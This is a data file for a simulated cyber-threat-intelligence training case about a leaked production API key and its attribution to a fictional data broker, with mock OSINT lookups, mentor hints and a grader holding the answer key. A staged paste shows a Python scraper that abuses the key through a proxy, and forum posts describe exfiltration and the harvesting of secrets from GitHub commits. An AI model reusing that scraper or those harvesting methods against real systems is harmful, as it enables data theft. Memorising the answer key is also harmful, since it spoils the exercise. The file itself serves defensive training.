      indicator: '185.174.136.92',
      type: 'IPv4 Address',
      verdict: 'malicious',
      detections: 19,
      totalEngines: 94,
      label: 'Offshore Data Staging & Webhook Sink (Bucharest)',
      metadata: {
        'ASN': 'AS206264 (Amarutu Technology Ltd / Bucharest Node)',
        'Country': 'RO (Romania · Bucharest)',
        'Associated Domains': 'vault-sync-ro.net',
        'Open Ports (Observed)': '22, 443, 8080'
      },
      tags: ['exfiltration', 'bulletproof-vps', 'k0r_v3x-infra', 'malicious'],
      vendors: [
        { engine: 'AbuseIPDB', result: 'Malicious (Confidence 95%)' },
        { engine: 'CrowdSec', result: 'Malicious' },
        { engine: 'ESET', result: 'Malicious' },
        { engine: 'Kaspersky', result: 'Malware' }
      ]
    },
    // Benign Red Herring: CI/CD Runner
    '34.159.118.42': {
      indicator: '34.159.118.42',
      type: 'IPv4 Address',
      verdict: 'clean',
      detections: 0,
      totalEngines: 94,
      label: 'Google Cloud Europe-West3 (Meridian CI/CD Runner)',
      metadata: {
        'ASN': 'AS396982 (Google Cloud)',
        'Country': 'DE (Germany · Frankfurt)',
        'Hostname': 'gcp-ci-runner-eu01.meridian-logistics.eu',
        'Verification': 'Authorized CI/CD smoke-test infrastructure (svc-ci-deploy)'
      },
      tags: ['clean', 'gcp', 'authorized-ci-cd'],
      vendors: [
        { engine: 'Google Safebrowsing', result: 'Clean' },
        { engine: 'AbuseIPDB', result: 'Clean (0%)' },
        { engine: 'ESET', result: 'Clean' }
      ]
    },
    '185.199.108.153': {
      indicator: '185.199.108.153',
      type: 'IPv4 Address',
      verdict: 'clean',
      detections: 0,
      totalEngines: 94,
      label: 'NordicFreight Europe AB Partner API',
      metadata: { 'ASN': 'AS54113', 'Country': 'SE (Sweden)', 'Hostname': 'nordicfreight.eu' },
      tags: ['clean', 'partner-api'],
      vendors: [{ engine: 'ESET', result: 'Clean' }, { engine: 'Microsoft', result: 'Clean' }]
    },
    '140.82.121.4': {
      indicator: '140.82.121.4',
      type: 'IPv4 Address',
      verdict: 'clean',
      detections: 0,
      totalEngines: 94,
      label: 'GitHub, Inc.',
      metadata: { 'ASN': 'AS36459', 'Country': 'US', 'Hostname': 'github.com' },
      tags: ['clean', 'github'],
      vendors: [{ engine: 'Microsoft', result: 'Clean' }]
    }
  };

  const whois = {
    '103.152.220.44': {
      query: '103.152.220.44',
      objectType: 'IPv4 Allocation (APNIC)',
      registrar: 'APNIC',
      created: '2024-08-19T00:00:00Z',
      updated: '2026-09-14T08:11:00Z',
      expires: 'N/A',
      registrantOrg: 'Kaopu Cloud HK Limited (SG VPS Range)',
      registrantCountry: 'SG',
      asn: 'AS138915',
      cidr: '103.152.220.0/24',
      status: ['ALLOCATED PORTABLE'],
      nameServers: ['ns1.kaopucloud.net', 'ns2.kaopucloud.net'],
      abuseEmail: 'abuse@kaopucloud.net'
    },
    'vault-sync-ro.net': {
      query: 'vault-sync-ro.net',
      objectType: 'Domain',
      registrar: 'Erannet International Inc. (IANA ID: 1868)',
      created: '2026-11-22T17:04:30Z (7 days ago)',
      updated: '2026-11-22T17:06:11Z',
      expires: '2027-11-22T17:04:30Z',
      registrantOrg: 'PRIVACY PROTECT SERVICE',
      registrantCountry: 'RO',
      status: ['clientTransferProhibited'],
      nameServers: ['ns1.ro-bulletdns.net', 'ns2.ro-bulletdns.net'],
      abuseEmail: 'abuse@erannet.com'
    },
    '185.174.136.92': {
      query: '185.174.136.92',
      objectType: 'IPv4 Allocation (RIPE NCC)',
      registrar: 'RIPE Network Coordination Centre',
      created: '2023-11-02T00:00:00Z',
      updated: '2026-10-11T15:20:00Z',
      expires: 'N/A',
      registrantOrg: 'Amarutu Technology Ltd (Bucharest VPS)',
      registrantCountry: 'RO',
      asn: 'AS206264',
      cidr: '185.174.136.0/24',
      status: ['ASSIGNED PA'],
      nameServers: ['ns1.amarutu.net', 'ns2.amarutu.net'],
      abuseEmail: 'abuse@amarutu.net'
    },
    '34.159.118.42': {
      query: '34.159.118.42',
      objectType: 'IPv4 Allocation (ARIN / Google Cloud)',
      registrar: 'ARIN',
      created: '2019-06-01T00:00:00Z',
      updated: '2026-04-12T00:00:00Z',
      expires: 'N/A',
      registrantOrg: 'Google LLC (Google Cloud europe-west3)',
      registrantCountry: 'DE',
      asn: 'AS396982',
      cidr: '34.159.0.0/16',
      status: ['Direct Allocation'],
      nameServers: ['ns1.google.com', 'ns2.google.com'],
      abuseEmail: 'network-abuse@google.com'
    }
  };

  const shodan = {
    '103.152.220.44': {
      ip: '103.152.220.44',
      asn: 'AS138915',
      org: 'Kaopu Cloud HK Limited',
      isp: 'Kaopu Singapore VPS',
      country: 'Singapore (Singapore)',
      lastSeen: '2026-11-29 03:50 UTC',
      hostnames: [],
      tags: ['vps', 'scraper'],
      services: [
        { port: 22, proto: 'tcp', product: 'OpenSSH 8.9p1 Ubuntu', banner: 'SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.10' },
        { port: 1080, proto: 'tcp', product: 'Dante SOCKS5', banner: 'SOCKS5 Proxy Active (Auth Required)' }
      ]
    },
    '185.174.136.92': {
      ip: '185.174.136.92',
      asn: 'AS206264',
      org: 'Amarutu Technology Ltd',
      isp: 'Amarutu Hosting RO',
      country: 'Romania (Bucharest)',
      lastSeen: '2026-11-29 03:15 UTC',
      hostnames: ['vault-sync-ro.net'],
      tags: ['vps', 'webhook-sink'],
      services: [
        { port: 22, proto: 'tcp', product: 'OpenSSH 9.2p1 Debian', banner: 'SSH-2.0-OpenSSH_9.2p1 Debian' },
        {
          port: 443,
          proto: 'tcp',
          product: 'Caddy / Reverse Proxy',
          banner: 'HTTP/1.1 200 OK\nServer: Caddy\nTLS CN: vault-sync-ro.net\nEndpoint: /hook/ingest (JSON Data Sink)'
        },
        { port: 8080, proto: 'tcp', product: 'MinIO Object Storage', banner: 'HTTP/1.1 403 Forbidden\nServer: MinIO\nBucket: dumps-eu-2026' }
      ]
    },
    '34.159.118.42': {
      ip: '34.159.118.42',
      asn: 'AS396982',
      org: 'Google Cloud (europe-west3)',
      isp: 'Google LLC',
      country: 'Germany (Frankfurt)',
      lastSeen: '2026-11-29 04:00 UTC',
      hostnames: ['gcp-ci-runner-eu01.meridian-logistics.eu'],
      tags: ['cloud', 'ci-cd'],
      services: []
    }
  };

  const shodanAliases = {
    'vault-sync-ro.net': '185.174.136.92',
    'gcp-ci-runner-eu01.meridian-logistics.eu': '34.159.118.42'
  };

  const dns = {
    'vault-sync-ro.net': {
      A: ['185.174.136.92'],
      TXT: ['"v=spf1 -all"'],
      MX: [],
      NS: ['ns1.ro-bulletdns.net.', 'ns2.ro-bulletdns.net.'],
      ttl: 300
    },
    'gcp-ci-runner-eu01.meridian-logistics.eu': {
      A: ['34.159.118.42'],
      TXT: ['"meridian-authorized-ci-runner"'],
      MX: [],
      NS: ['ns1.meridian-logistics.eu.'],
      ttl: 3600
    }
  };

  const geoip = {
    '103.152.220.44': {
      ip: '103.152.220.44',
      city: 'Singapore',
      country: 'Singapore (SG)',
      lat: 1.3521,
      lon: 103.8198,
      asn: 'AS138915',
      org: 'Kaopu Cloud HK Limited',
      verdict: 'malicious',
      context: 'Foreign scraper proxy used to abuse leaked API key sk_live_mrdn_94a8f2c1e7b03d56 on API-GW-02.'
    },
    '185.174.136.92': {
      ip: '185.174.136.92',
      city: 'Bucharest',
      country: 'Romania (RO)',
      lat: 44.4268,
      lon: 26.1025,
      asn: 'AS206264',
      org: 'Amarutu Technology Ltd',
      verdict: 'malicious',
      context: 'Secondary C2 / webhook & MinIO exfiltration drop server (vault-sync-ro.net) linked to threat actor k0r_v3x.'
    },
    '34.159.118.42': {
      ip: '34.159.118.42',
      city: 'Frankfurt',
      country: 'Germany (DE)',
      lat: 50.1155,
      lon: 8.6724,
      asn: 'AS396982',
      org: 'Google Cloud (europe-west3)',
      verdict: 'clean',
      context: 'Authorized Meridian CI/CD QA runner (svc-ci-deploy; gcp-ci-runner-eu01.meridian-logistics.eu).'
    },
    '185.199.108.153': {
      ip: '185.199.108.153',
      city: 'Stockholm',
      country: 'Sweden (SE)',
      lat: 59.3293,
      lon: 18.0686,
      asn: 'AS54113',
      org: 'NordicFreight Europe AB',
      verdict: 'clean',
      context: 'Legitimate shipping partner API traffic.'
    },
    '140.82.121.4': {
      ip: '140.82.121.4',
      city: 'Ashburn, VA',
      country: 'United States (US)',
      lat: 39.0438,
      lon: -77.4874,
      asn: 'AS36459',
      org: 'GitHub, Inc.',
      verdict: 'clean',
      context: 'GitHub source code hosting.'
    }
  };

  /* ------------------------------------------------------------------------
     3b. Phase 5 OSINT Sources: Code / Paste Search & Threat Forum
     ------------------------------------------------------------------------ */
  const codePaste = [
    {
      id: 'cp-001',
      platform: 'GitHub Public Commit (Cached)',
      title: 'Initial prototype commit — .env.example (Deleted Repo Mirror)',
      repo: 'github.com/t-kowalski-dev/meridian-customs-sdk',
      filePath: '.env.example',
      author: 't-kowalski-dev',
      timestamp: '2026-11-28 22:14 UTC',
      snippet:
        '# Meridian EU Freight & Customs API Prototype\n' +
        'API_BASE_URL=https://api.meridian-logistics.eu/v2\n' +
        'MERIDIAN_API_KEY=sk_live_mrdn_94a8f2c1e7b03d56\n' +
        'EXPORT_BATCH_LIMIT=5000\n' +
        '# TODO: replace with staging token before pushing!',
      tags: ['github-leak', 'hardcoded-secret', 'env-file', 'deleted-repo'],
      keywords: ['meridian-customs-sdk', 'sk_live_mrdn_94a8f2c1e7b03d56', 't-kowalski', 'meridian-logistics.eu']
    },
    {
      id: 'cp-002',
      platform: 'Pastebin Public Paste',
      title: 'eu_logistics_scraper.py — live key harvest',
      repo: 'pastebin.local/raw/9XmK4vQ2',
      filePath: 'eu_logistics_scraper.py',
      author: 'k0r_v3x',
      forumPivotHandle: 'k0r_v3x',
      timestamp: '2026-11-29 03:54 UTC',
      snippet:
        '# scraped from fresh github push (meridian-customs-sdk) — author: k0r_v3x\n' +
        'import requests\n' +
        'KEY = "sk_live_mrdn_94a8f2c1e7b03d56"\n' +
        'PROXIES = {"https": "socks5h://103.152.220.44:1080"}\n' +
        'r = requests.get("https://api.meridian-logistics.eu/v2/customers/export?limit=5000",\n' +
        '                 headers={"Authorization": f"Bearer {KEY}"}, proxies=PROXIES)\n' +
        '# mirror dump to BreachRelay thread storage after pull',
      tags: ['pastebin', 'scraper-script', 'credential-abuse', 'actor-handle'],
      keywords: ['k0r_v3x', 'sk_live_mrdn_94a8f2c1e7b03d56', '103.152.220.44', 'meridian-customs-sdk']
    }
  ];

  const threatForum = [
    {
      handle: 'k0r_v3x',
      aliases: ['VortexBroker', 'kv3x_ops'],
      forum: 'BreachRelay Underground Forum',
      role: 'Cloud & API Access Broker',
      registered: '2024-03-18 UTC',
      reputation: 'Trusted Seller · 412 Posts · 19 Escrow Deals',
      summary:
        'Runs automated GitHub commit scrapers harvesting live API keys (`sk_live_*`, cloud tokens), pivots through Southeast Asian SOCKS5 VPS nodes, and stages stolen JSON exports on Romanian object storage.',
      linkedInfra: [
        { type: 'ipv4', value: '103.152.220.44', label: 'SG Scraper Proxy' },
        { type: 'domain', value: 'vault-sync-ro.net', label: 'Secondary Exfil / Webhook Domain' },
        { type: 'ipv4', value: '185.174.136.92', label: 'RO MinIO Drop Server' }
      ],
      posts: [
        {
          title: '[SELLING] Fresh EU Logistics API Dump — 11.4k B2B Customer & Q4 Invoice Records',
          board: '/databases/europe-corporate',
          date: '2026-11-29 04:42 UTC',
          body:
            'Fresh pull from Meridian Logistics EU (customs & freight REST API) grabbed via leaked GitHub prod key (`meridian-customs-sdk`).\n\n' +
            'Pulled 11,400 customer & Q4 billing records cleanly through my SG node (103.152.220.44) and hooked live webhook mirroring to `https://vault-sync-ro.net/hook/ingest` (185.174.136.92) until they rotate the token.\n\n' +
            'Sample schema + escrow via BreachRelay PM — @k0r_v3x (aka VortexBroker).'
        },
        {
          title: 'Re: Best automated GitHub .env regex watchers in 2026?',
          board: '/tools/cloud-harvesting',
          date: '2026-11-19 19:08 UTC',
          body:
            'Always alert on `sk_live_` and `ghp_` commits within 60 seconds — half the devs delete the repo inside 2 hours, so mirror the commit fast and stage to private MinIO.'
        }
      ],
      keywords: ['k0r_v3x', 'vortexbroker', 'vault-sync-ro.net', '103.152.220.44', '185.174.136.92', 'meridian']
    }
  ];

  /* ------------------------------------------------------------------------
     4. TeamChat Onboarding & Clear Non-Spoiler Medium Hints
     ------------------------------------------------------------------------ */
  const teamchat = {
    triageChannelName: 'inc-2026-05-triage',
    triageTopic: 'Active Incident Triage // API-GW-02 & DEV-SRV-04 (Medium)',
    triageMessages: [
      {
        author: 'SOC-Automation',
        initials: 'SA',
        role: 'SOAR Bot',
        kind: 'system',
        time: '04:20',
        body:
          '[ESCALATION INC-2026-05] DLP threshold exceeded on API-GW-02 (11,400 customer & invoice records exported, 14.6 MB). Contractor Tomasz Kowalski also reported a possible accidental public GitHub push.'
      },
      {
        author: 'Marek Novák',
        initials: 'MN',
        role: 'Lead CTI Analyst',
        kind: 'mentor',
        time: '06:12',
        body:
          'Assigned INC-2026-05 to you. This is a classic leaked-credential -> OSINT attribution workflow. Use the new LogViewer Regex presets and OSINT Browser tabs (Code / Paste Search + Threat Forum) to connect the dots.'
      }
    ],
    dmMessages: [
      {
        author: 'Marek Novák',
        initials: 'MN',
        role: 'Lead CTI Analyst',
        kind: 'mentor',
        time: '06:15',
        body:
          'Welcome to INC-2026-05 ("Leaked Credentials & Threat Actor Attribution" — Medium).\n\n' +
          'We had an unauthorized bulk customer export on API-GW-02 overnight, and an integration contractor thinks he may have pushed a secret to GitHub. Start by triaging Mail Client and hunting in LogViewer (try the new `.*` Regex mode or `API Keys / Tokens` preset, and remember you can click detected IOCs directly to pivot!).\n\n' +
          'Once you find the leaked credential, pivot into the new **Code / Paste Search** and **Threat Forum** tabs in OSINT Browser to attribute the actor and identify their secondary infrastructure. Ping me below if you want a nudge.'
      }
    ],
    hints: [
      {
        id: 'c3-start',
        question: 'Where should I start on INC-2026-05?',
        reply:
          'Check Mail Client first: you have the API Gateway DLP alert, a note from contractor Tomasz Kowalski naming the repository he pushed, and a Platform Engineering notice that helps you rule out our authorized CI/CD smoke-test bot. Then open LogViewer and try the `API Keys / Tokens` Regex preset.'
      },
      {
        id: 'c3-redherring',
        question: 'I see lots of requests from 34.159.118.42 — is that the attacker?',
        reply:
          'Always verify before attributing! Check the Platform Engineering email in Mail Client and look up 34.159.118.42 in VirusTotal / GeoIP Map. Compare its endpoints and token prefix against the bulk `/v2/customers/export` calls.'
      },
      {
        id: 'c3-codepaste',
        question: 'I found a leaked API key in LogViewer — how do I trace the leak?',
        reply:
          'Click the leaked `sk_live_...` token directly in LogViewer to open the Click-to-Pivot menu and select **Search Code / Paste** (or paste it manually into the OSINT Browser -> Code / Paste Search tab). Look closely at BOTH search results — one shows the accidental GitHub commit, and the other reveals who scraped it.'
      },
      {
        id: 'c3-forum',
        question: 'How do I attribute the threat actor and find secondary infrastructure?',
        reply:
          'Take the threat actor handle you discovered in the Pastebin result and click the pivot button (or search it in the **Threat Forum** tab of OSINT Browser). Read the actor\'s latest post carefully — it links directly to their secondary exfiltration/webhook domain, which you can also cross-check in LogViewer, WHOIS, VirusTotal, and the GeoIP Map.'
      },
      {
        id: 'c3-report',
        question: 'What do I need in the INC-2026-05 report?',
        reply:
          'In CaseNotes -> Incident Report, provide: the leaked production API key, the threat actor handle, the malicious external source IP that performed the API scrape, the secondary C2 / exfiltration domain, the exact MITRE ATT&CK techniques backed by evidence (unsecured credentials in files, valid accounts, and exfiltration over web service), and the proper TLP classification.'
      }
    ]
  };

  /* ------------------------------------------------------------------------
     5. Case 05 Peer-Review Evaluation & Report Schema
     ------------------------------------------------------------------------ */
  const evaluation = {
    fields: [
      {
        key: 'leakedApiKey',
        label: 'Leaked API Key / Identifier',
        hint: 'sk_live_...',
        placeholder: 'Paste the compromised production API key...',
        stixType: 'apikey'
      },
      {
        key: 'actorHandle',
        label: 'Threat Actor Handle',
        hint: 'Forum / Paste alias',
        placeholder: 'Enter attributed threat actor handle...',
        stixType: 'threat_actor'
      },
      {
        key: 'sourceIp',
        label: 'Malicious Source IP (API Scrape)',
        hint: 'IPv4',
        placeholder: 'Enter foreign IP that abused the API key...',
        stixType: 'ipv4'
      },
      {
        key: 'secondaryDomain',
        label: 'Secondary C2 / Exfiltration Domain',
        hint: 'e.g. example[.]net',
        placeholder: 'Enter secondary webhook / exfil domain...',
        stixType: 'domain'
      }
    ],
    leakedApiKey: 'sk_live_mrdn_94a8f2c1e7b03d56',
    validActorHandles: ['k0r_v3x', 'vortexbroker'],
    sourceIp: '103.152.220.44',
    secondaryIp: '185.174.136.92',
    redHerringIp: '34.159.118.42',
    secondaryDomain: 'vault-sync-ro.net',
    mitreOptions: [
      {
        id: 'T1552.001',
        name: 'Unsecured Credentials: Credentials in Files',
        tactic: 'Credential Access',
        correct: true,
        reason: 'Production API key sk_live_mrdn_94a8f2c1e7b03d56 was exposed in a publicly pushed .env.example file.'
      },
      {
        id: 'T1078',
        name: 'Valid Accounts',
        tactic: 'Initial Access',
        correct: true,
        reason: 'The actor authenticated cleanly to API-GW-02 using the valid production API credential.'
      },
      {
        id: 'T1567',
        name: 'Exfiltration Over Web Service',
        tactic: 'Exfiltration',
        correct: true,
        reason: 'Customer/invoice data was bulk-exported over HTTPS API calls and mirrored via outbound HTTPS webhook to vault-sync-ro.net.'
      },
      {
        id: 'T1566.001',
        name: 'Spearphishing Attachment',
        tactic: 'Initial Access',
        correct: false,
        reason: 'No phishing email attachment occurred in INC-2026-05; credentials were leaked via a public GitHub push.'
      },
      {
        id: 'T1486',
        name: 'Data Encrypted for Impact',
        tactic: 'Impact',
        correct: false,
        reason: 'No files were encrypted for ransom; the actor scraped and listed the database for sale.'
      },
      {
        id: 'T1055',
        name: 'Process Injection',
        tactic: 'Defense Evasion',
        correct: false,
        reason: 'No host-level memory or process injection telemetry was observed on API-GW-02 or DEV-SRV-04.'
      }
    ],
    recommendedTlp: 'TLP:AMBER',
    tlpOptions: [
      { value: 'TLP:CLEAR', label: 'TLP:CLEAR — Unlimited disclosure' },
      { value: 'TLP:GREEN', label: 'TLP:GREEN — Limited to community' },
      { value: 'TLP:AMBER', label: 'TLP:AMBER — Limited to organization / need-to-know' },
      { value: 'TLP:RED', label: 'TLP:RED — Eyes and ears only (named recipients)' }
    ],
    evaluate: function (draft, normalize) {
      const items = [];

      // 1. Leaked API Key
      const cleanKey = String(draft.leakedApiKey || '')
        .trim()
        .replace(/^bearer\s+/i, '')
        .replace(/^api[_-]?key[=:]\s*/i, '');
      if (cleanKey === evaluation.leakedApiKey) {
        items.push({
          label: 'Leaked API Key / Identifier',
          status: 'pass',
          detail: 'Accurate. Verified production API key leaked via meridian-customs-sdk and abused on API-GW-02.'
        });
      } else if (cleanKey.toLowerCase().includes('ci_qa_health')) {
        items.push({
          label: 'Leaked API Key / Identifier',
          status: 'miss',
          detail: 'That token belongs to our authorized CI/CD smoke-test runner (svc-ci-deploy). Use the API Keys / Tokens Regex preset in LogViewer to isolate the production key.'
        });
      } else {
        items.push({
          label: 'Leaked API Key / Identifier',
          status: 'miss',
          detail: cleanKey
            ? 'Submitted credential does not match the compromised production key. Check the bulk export events on API-GW-02 in LogViewer.'
            : 'Missing. Extract the `sk_live_...` API key from the anomalous export logs on API-GW-02.'
        });
      }

      // 2. Threat Actor Handle
      const cleanHandle = String(draft.actorHandle || '').trim().replace(/^@/, '').toLowerCase();
      if (cleanHandle && evaluation.validActorHandles.includes(cleanHandle)) {
        items.push({
          label: 'Threat Actor Handle',
          status: 'pass',
          detail: 'Accurate. Attributed the scrape and BreachRelay listing to tracked broker k0r_v3x (aka VortexBroker).'
        });
      } else if (cleanHandle.includes('kowalski')) {
        items.push({
          label: 'Threat Actor Handle',
          status: 'miss',
          detail: 't-kowalski-dev is our internal contractor who accidentally committed the key, not the external threat actor. Check the Pastebin entry in Code / Paste Search for the actor handle.'
        });
      } else {
        items.push({
          label: 'Threat Actor Handle',
          status: 'miss',
          detail: cleanHandle
            ? 'Handle does not match the threat actor behind INC-2026-05. Search the leaked API key in OSINT Browser -> Code / Paste Search, then pivot to Threat Forum.'
            : 'Missing. Pivot from the leaked API key in Code / Paste Search to uncover the threat actor handle.'
        });
      }

      // 3. Malicious Source IP
      const cleanIp = normalize(draft.sourceIp);
      if (cleanIp === evaluation.sourceIp) {
        items.push({
          label: 'Malicious Source IP (API Scrape)',
          status: 'pass',
          detail: 'Accurate. Verified Singapore proxy node (AS138915) used to execute the 11,400-record API export.'
        });
      } else if (cleanIp === evaluation.redHerringIp) {
        items.push({
          label: 'Malicious Source IP (API Scrape)',
          status: 'miss',
          detail: 'Red herring caught! 34.159.118.42 is Meridian\'s authorized GCP CI/CD runner (Platform Engineering email & VirusTotal 0/94 Clean). Check the IP performing `/v2/customers/export`.'
        });
      } else if (cleanIp === evaluation.secondaryIp) {
        items.push({
          label: 'Malicious Source IP (API Scrape)',
          status: 'warn',
          detail: 'Close — 185.174.136.92 is the actor\'s secondary Bucharest webhook/staging server. Report the foreign IP that directly authenticated and scraped API-GW-02.'
        });
      } else {
        items.push({
          label: 'Malicious Source IP (API Scrape)',
          status: 'miss',
          detail: cleanIp
            ? 'Submitted IP does not match the external source scraping API-GW-02. Inspect the bulk export logs and verify on VirusTotal / GeoIP Map.'
            : 'Missing. Identify the external IPv4 that performed the unauthorized `/v2/customers/export` calls.'
        });
      }

      // 4. Secondary C2 / Exfiltration Domain
      const cleanDom = normalize(draft.secondaryDomain);
      if (cleanDom === evaluation.secondaryDomain) {
        items.push({
          label: 'Secondary C2 / Exfiltration Domain',
          status: 'pass',
          detail: 'Accurate. Corroborated the newly registered Romanian webhook/exfiltration domain across Threat Forum, API-GW-02 logs, and VirusTotal.'
        });
      } else {
        items.push({
          label: 'Secondary C2 / Exfiltration Domain',
          status: 'miss',
          detail: cleanDom
            ? 'Submitted domain does not match the actor\'s secondary staging/webhook domain. Check the Threat Forum post for k0r_v3x and EVT-3023/3024 in LogViewer.'
            : 'Missing. Check the Threat Forum profile for the threat actor (and webhook registration logs) to find their secondary exfiltration domain.'
        });
      }

      return items;
    }
  };

  /* ------------------------------------------------------------------------
     Attach & Register Case 05
     ------------------------------------------------------------------------ */
  const case03Data = {
    caseId: 'INC-2026-05',
    shortLabel: 'INC-2026-05 — Leaked Credentials & Attribution (Medium)',
    title: 'Leaked Credentials & Threat Actor Attribution',
    difficulty: 'Medium',
    affectedAsset: 'API-GW-02 & DEV-SRV-04 (prod-customs-integration)',
    hqLocation: { label: 'Meridian HQ (Frankfurt, DE)', lat: 50.1109, lon: 8.6821 },
    emails: emails,
    logs: logs,
    osint: {
      virustotal: virustotal,
      whois: whois,
      shodan: shodan,
      shodanAliases: shodanAliases,
      dns: dns,
      geoip: geoip,
      codePaste: codePaste,
      threatForum: threatForum
    },
    teamchat: teamchat,
    evaluation: evaluation
  };

  CTIOS.data = CTIOS.data || {};
  CTIOS.data.case03 = case03Data;
  if (typeof CTIOS.registerCase === 'function') {
    CTIOS.registerCase(case03Data);
  }
})(window);
